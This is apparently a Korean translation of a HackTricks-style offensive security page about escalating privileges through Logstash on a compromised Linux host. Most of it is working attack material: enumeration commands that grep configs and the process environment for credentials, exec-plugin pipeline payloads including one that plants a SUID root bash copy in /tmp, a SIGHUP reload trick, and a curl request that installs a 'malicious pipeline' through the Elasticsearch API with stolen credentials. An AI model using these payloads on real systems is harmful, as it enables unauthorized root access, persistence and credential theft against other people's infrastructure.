# <span class="translation-source-anchor" id="logstash-privilege-escalation"></span>Logstash 권한 상승

{{#include ../../banners/hacktricks-training.md}}

## Logstash

Logstash는 **로그를 수집, 변환, 전달**하는 데 사용되며, 이 과정은 **파이프라인**이라는 시스템을 통해 이루어집니다. 이러한 파이프라인은 **입력**, **필터**, **출력** 단계로 구성됩니다.<sup>[[4]](#references)</sup> Logstash가 침해된 시스템에서 실행될 때 흥미로운 상황이 발생합니다.

### <span class="translation-source-anchor" id="pipeline-configuration"></span>파이프라인 구성

Debian 및 RPM 패키지로 설치한 경우 파이프라인은 **/etc/logstash/pipelines.yml**을 통해 구성되며, 이 파일에는 파이프라인 구성 파일의 위치가 나열됩니다. 다른 배포판에서는 Logstash의 `path.settings` 디렉터리에 `pipelines.yml`을 둡니다.<sup>[[5]](#references)[[6]](#references)</sup>

```yaml
# Define your pipelines here. Multiple pipelines can be defined.
# For details on multiple pipelines, refer to the documentation:
# https://www.elastic.co/guide/en/logstash/current/multiple-pipelines.html

- pipeline.id: main
  path.config: "/etc/logstash/conf.d/*.conf"
- pipeline.id: example
  path.config: "/usr/share/logstash/pipeline/1*.conf"
  pipeline.workers: 6
```

이 파일에서 파이프라인 구성이 포함된 **.conf** 파일의 위치를 확인할 수 있습니다. **Elasticsearch 출력**을 사용하는 경우 `user`/`password`, `cloud_auth` 또는 `api_key` 설정을 확인하세요. 계정의 유효 권한은 Elasticsearch에 따라 달라집니다. `path.config` 글로브는 해당 파이프라인에서 일치하는 모든 파일을 불러옵니다.<sup>[[6]](#references)[[7]](#references)[[11]](#references)</sup>

Logstash를 `-f <directory>`와 함께 시작하면 `pipelines.yml` 대신 `-f`가 우선 적용되며, **해당 디렉터리의 모든 파일이 사전순으로 연결되어 단일 구성으로 파싱됩니다**.<sup>[[6]](#references)[[7]](#references)</sup> 이로 인해 공격 측면에서 두 가지 함의가 있습니다:

- `000-input.conf` 또는 `zzz-output.conf`와 같은 파일을 추가하면 최종 파이프라인의 조립 방식이 달라질 수 있습니다.
- 형식이 잘못된 파일은 결합된 구성의 유효성 검사를 실패하게 만들 수 있습니다. 다시 불러오는 동안 Logstash는 이전 파이프라인을 유지하므로, 자동 다시 불러오기에 의존하기 전에 페이로드를 검증하세요.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="fast-enumeration-on-a-compromised-host"></span>침해된 호스트에서 빠르게 정보 수집하기

Logstash가 설치된 시스템에서 다음을 빠르게 확인하세요:

```bash
ps aux | grep -i logstash
systemctl cat logstash 2>/dev/null
cat /etc/logstash/pipelines.yml 2>/dev/null
cat /etc/logstash/logstash.yml 2>/dev/null
find /etc/logstash /usr/share/logstash -maxdepth 3 -type f \( -name '*.conf' -o -name 'logstash.yml' -o -name 'pipelines.yml' \) -ls
rg -n --hidden -S 'password|passwd|api[_-]?key|cloud_auth|ssl_keystore_password|truststore_password|user\s*=>|hosts\s*=>' /etc/logstash /usr/share/logstash 2>/dev/null
```

로컬 모니터링 API에 연결할 수 있는지도 확인하세요. 기본적으로 이 API는 **127.0.0.1:9600**에 바인딩되며, 호스트에 접근한 뒤라면 대개 충분합니다.<sup>[[8]](#references)</sup>

```bash
curl -s http://127.0.0.1:9600/?pretty
curl -s http://127.0.0.1:9600/_node/pipelines?pretty
curl -s http://127.0.0.1:9600/_node/stats/pipelines?pretty
```

이 엔드포인트에서는 파이프라인 ID와 설정, 런타임 지표, 구성 다시 불러오기의 성공/실패 카운터를 확인할 수 있어 변경 사항이 적용되었는지 확인하는 데 도움이 됩니다.<sup>[[8]](#references)[[17]](#references)[[18]](#references)</sup>

복구한 자격 증명이 **Elasticsearch**에 대한 것이라면 [Elasticsearch에 관한 이 다른 페이지](../../network-services-pentesting/9200-pentesting-elasticsearch.md)를 확인하세요.

### <span class="translation-source-anchor" id="file-input-feeding-a-dynamic-command-output"></span>파일 입력에서 동적 명령 출력으로 연결

현재 사용자에게 파이프라인 구성 파일은 읽기 전용이더라도, [파일 입력](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-file)이 사용자가 쓸 수 있는 경로를 감시할 수 있습니다. 해당 입력에서 시작해 로드된 파이프라인을 따라가며 [Grok 필드 캡처](https://www.elastic.co/docs/reference/logstash/plugins/plugins-filters-grok)를 거쳐 [exec 출력](https://www.elastic.co/docs/reference/logstash/plugins/plugins-outputs-exec)으로 이어지는지 확인하세요. exec 출력은 `command`를 셸에서 실행하며, 셸 메타문자를 정화하지 않은 채 `%{field}` 값을 대체합니다. 쓰기 가능한 입력 경로가 권한 상승의 단서가 되려면 실행 중인 서비스가 더 높은 권한으로 동작하고, 사용자의 파일이 실제로 감시 중인 입력에 들어갈 수 있으며, 필터와 출력 조건이 그 내용을 명령 필드로 전달하고, 해당 출력 플러그인이 설치되어 활성화되어 있어야 합니다. 디렉터리의 탐색 및 쓰기 권한, 파일 입력의 추적 상태, 유효 서비스 계정을 각각 확인하세요. 수동으로 정보를 수집하는 동안에는 테스트 이벤트를 쓰거나 출력을 호출하지 마세요.

### <span class="translation-source-anchor" id="privilege-escalation-via-writable-pipelines"></span>쓰기 가능한 파이프라인을 통한 권한 상승

권한 상승을 시도하려면 먼저 Logstash 서비스가 실제로 어떤 사용자로 실행 중인지 확인하세요. root 또는 **logstash** 사용자라고 가정하지 마세요. 다음 기준 중 **하나**를 충족해야 합니다:

- 파이프라인 **.conf** 파일에 **쓰기 권한**이 있거나 **또는**
- **/etc/logstash/pipelines.yml** 파일에서 와일드카드를 사용하며 대상 폴더에 쓸 수 있습니다.<sup>[[6]](#references)[[7]](#references)</sup>

또한 다음 조건 중 **하나**를 충족해야 합니다:

- Logstash 서비스를 다시 시작할 수 있거나 **또는**
- **/etc/logstash/logstash.yml** 파일에서 **config.reload.automatic: true**로 설정되어 있습니다.<sup>[[1]](#references)[[15]](#references)</sup>

설정에 와일드카드가 있는 경우, 이 와일드카드와 일치하는 파일을 만들면 명령을 실행할 수 있습니다.<sup>[[7]](#references)[[9]](#references)</sup> 예를 들면 다음과 같습니다:

```bash
input {
  exec {
    command => "whoami"
    interval => 120
  }
}

output {
  file {
    path => "/tmp/output.log"
    codec => rubydebug
  }
}
```

여기서 **interval**은 초 단위 실행 주기를 지정합니다. 이 예시에서는 **whoami** 명령이 120초마다 실행되고, 출력은 **/tmp/output.log**에 기록됩니다.<sup>[[9]](#references)</sup>

**/etc/logstash/logstash.yml**에서 **config.reload.automatic: true**로 설정하면 Logstash는 다시 시작하지 않아도 새 파이프라인 설정이나 수정된 파이프라인 설정을 자동으로 감지하고 적용합니다.<sup>[[1]](#references)[[15]](#references)</sup> 와일드카드가 없다면 기존 설정도 수정할 수 있지만, 서비스 중단을 피하려면 주의해야 합니다.

### <span class="translation-source-anchor" id="more-reliable-pipeline-payloads"></span>더 안정적인 파이프라인 페이로드

`exec` 입력 플러그인은 현재 릴리스에서도 작동하며 `interval` 또는 `schedule` 중 하나가 필요합니다. Logstash JVM을 **포크**하여 실행하므로 메모리가 부족하면 페이로드가 조용히 실행되는 대신 `ENOMEM` 오류로 실패할 수 있습니다.<sup>[[9]](#references)</sup>

서비스에 root 소유의 SUID 파일을 만들 권한이 있다면, 실용적인 권한 상승 페이로드는 지속적으로 남는 흔적을 생성하는 것입니다:

```bash
input {
  exec {
    command => "cp /bin/bash /tmp/logroot && chown root:root /tmp/logroot && chmod 4755 /tmp/logroot"
    interval => 300
  }
}
output {
  null {}
}
```

다시 시작할 권한은 없지만 프로세스에 신호를 보낼 수 있다면, Logstash는 유닉스 계열 시스템에서 **SIGHUP** 신호를 통한 재로드도 지원합니다:<sup>[[1]](#references)</sup>

```bash
kill -SIGHUP $(pgrep -f logstash)
```

모든 플러그인이 재로드를 지원하는 것은 아닙니다. 예를 들어 **stdin** 입력은 자동 재로드를 방해하므로 `config.reload.automatic`이 항상 변경 사항을 적용한다고 가정하지 마세요.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="stealing-secrets-from-logstash"></span>Logstash에서 비밀 정보 탈취하기

코드 실행에만 집중하기 전에 Logstash가 이미 접근할 수 있는 데이터를 수집하세요:

- 자격 증명은 `elasticsearch {}` 출력, `http_poller` URL/설정, JDBC 입력 또는 클라우드 관련 설정에 포함될 수 있습니다. 이러한 플러그인에는 검색해 볼 만한 자격 증명 필드가 있습니다.<sup>[[11]](#references)[[12]](#references)[[13]](#references)</sup>
- 보안 설정은 **`/etc/logstash/logstash.keystore`** 또는 다른 `path.settings` 디렉터리에 있을 수 있습니다.<sup>[[5]](#references)[[10]](#references)</sup>
- 키스토어 암호는 **`LOGSTASH_KEYSTORE_PASS`** 를 통해 전달될 수 있으며, RPM/DEB 설치에서는 서비스 환경 변수를 **`/etc/sysconfig/logstash`** 에서 불러옵니다.<sup>[[10]](#references)</sup>
- `${VAR}`를 사용한 환경 변수 치환은 Logstash 시작 시 처리되므로 서비스 환경을 확인해 볼 가치가 있습니다.<sup>[[14]](#references)</sup>

유용한 점검:

```bash
ls -l /etc/logstash /etc/logstash/logstash.keystore 2>/dev/null
strings /etc/logstash/conf.d/*.conf 2>/dev/null | head
tr '\0' '\n' < /proc/$(pgrep -o -f logstash)/environ 2>/dev/null | sort
cat /etc/sysconfig/logstash 2>/dev/null
journalctl -u logstash --no-pager 2>/dev/null | tail -n 200
ls -lah /var/log/logstash 2>/dev/null
```

특정 상황에서 Logstash가 키스토어에 저장되어 설정에서 참조되는 비밀 정보를 비롯한 민감한 정보를 로그에 기록한 사실이 **CVE-2023-46672**에서 드러났으므로 이 점도 확인해야 합니다. 해당 상황이 적용될 수 있다면 이전 Logstash 로그와 `journald` 항목을 검토하세요.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="centralized-pipeline-management-abuse"></span>중앙 집중식 파이프라인 관리 악용

일부 환경에서는 호스트가 로컬 **에 의존하지** 않습니다. `.conf` 파일을 전혀 사용하지 않습니다. **`xpack.management.enabled: true`** 가 구성되어 있으면 Logstash는 Elasticsearch/Kibana에서 중앙 관리형 파이프라인을 가져올 수 있으며, 이 모드를 활성화하면 로컬 파이프라인 구성은 더 이상 기준 정보가 아닙니다.<sup>[[2]](#references)</sup>

이는 다른 공격 경로가 있음을 의미합니다.

1. 로컬 Logstash 설정, 키 저장소 또는 로그에서 Elastic 자격 증명을 복구합니다.<sup>[[3]](#references)[[10]](#references)</sup>
2. 계정에 **`manage_logstash_pipelines`** 클러스터 권한이 있는지 확인합니다.<sup>[[16]](#references)</sup>
3. 중앙 관리형 파이프라인을 만들거나 교체하여 다음 폴링 주기에 Logstash 호스트가 페이로드를 실행하도록 합니다.<sup>[[2]](#references)[[16]](#references)</sup>

이 기능에 사용되는 Elasticsearch API는 다음과 같습니다.<sup>[[16]](#references)</sup>

```bash
curl -X PUT http://ELASTIC:9200/_logstash/pipeline/pwned \
  -H 'Content-Type: application/json' \
  -u user:password \
  -d '{
    "description": "malicious pipeline",
    "last_modified": "2026-01-02T02:50:51.250Z",
    "username": "user",
    "pipeline": "input { exec { command => \"id > /tmp/.ls-rce\" interval => 120 } } output { null {} }",
    "pipeline_metadata": {"type": "logstash_pipeline", "version": "1"},
    "pipeline_settings": {
      "pipeline.workers": 1,
      "pipeline.batch.size": 1,
      "pipeline.batch.delay": 50,
      "queue.type": "memory",
      "queue.max_bytes": "1gb",
      "queue.checkpoint.writes": 1024
    }
  }'
```

로컬 파일이 읽기 전용이지만 Logstash가 이미 원격에서 파이프라인을 가져오도록 등록되어 있는 경우 특히 유용합니다.<sup>[[2]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Elastic 문서: 구성 파일 다시 로드](https://www.elastic.co/guide/en/logstash/8.19/reloading-config.html)
- [2] [Elastic 문서: 중앙 집중식 파이프라인 관리 구성](https://www.elastic.co/guide/en/logstash/8.19/configuring-centralized-pipelines.html)
- [3] [Logstash 8.11.1 보안 업데이트(ESA-2023-26) - CVE-2023-46672](https://discuss.elastic.co/t/logstash-8-11-1-security-update-esa-2023-26/347191)
- [4] [Elastic 문서: Logstash 파이프라인 만들기](https://www.elastic.co/docs/reference/logstash/creating-logstash-pipeline)
- [5] [Elastic 문서: Logstash 디렉터리 레이아웃](https://www.elastic.co/docs/reference/logstash/dir-layout)
- [6] [Elastic 문서: 여러 파이프라인](https://www.elastic.co/docs/reference/logstash/multiple-pipelines)
- [7] [Elastic 문서: 명령줄에서 Logstash 실행](https://www.elastic.co/docs/reference/logstash/running-logstash-command-line)
- [8] [Elastic 문서: API를 사용하여 Logstash 모니터링](https://www.elastic.co/docs/reference/logstash/monitoring-logstash)
- [9] [Elastic 문서: Exec 입력 플러그인](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-exec)
- [10] [Elastic 문서: 보안 설정용 비밀 키 저장소](https://www.elastic.co/docs/reference/logstash/keystore)
- [11] [Elastic 문서: Elasticsearch 출력 플러그인](https://www.elastic.co/docs/reference/logstash/plugins/plugins-outputs-elasticsearch)
- [12] [Elastic 문서: Http_poller 입력 플러그인](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-http_poller)
- [13] [Elastic 문서: Jdbc 입력 플러그인](https://www.elastic.co/docs/reference/logstash/plugins/plugins-inputs-jdbc)
- [14] [Elastic 문서: 환경 변수 사용](https://www.elastic.co/docs/reference/logstash/environment-variables)
- [15] [Elastic 문서: logstash.yml](https://www.elastic.co/docs/reference/logstash/logstash-settings-file)
- [16] [Elasticsearch API: Logstash 파이프라인 생성 또는 업데이트](https://www.elastic.co/docs/api/doc/elasticsearch/operation/operation-logstash-put-pipeline)
- [17] [Logstash API: 파이프라인 설정 가져오기](https://www.elastic.co/docs/api/doc/logstash/operation/operation-nodeinfopipelines)
- [18] [Logstash API: 파이프라인 통계 가져오기](https://www.elastic.co/docs/api/doc/logstash/operation/operation-nodestatspipelines)

{{#include ../../banners/hacktricks-training.md}}
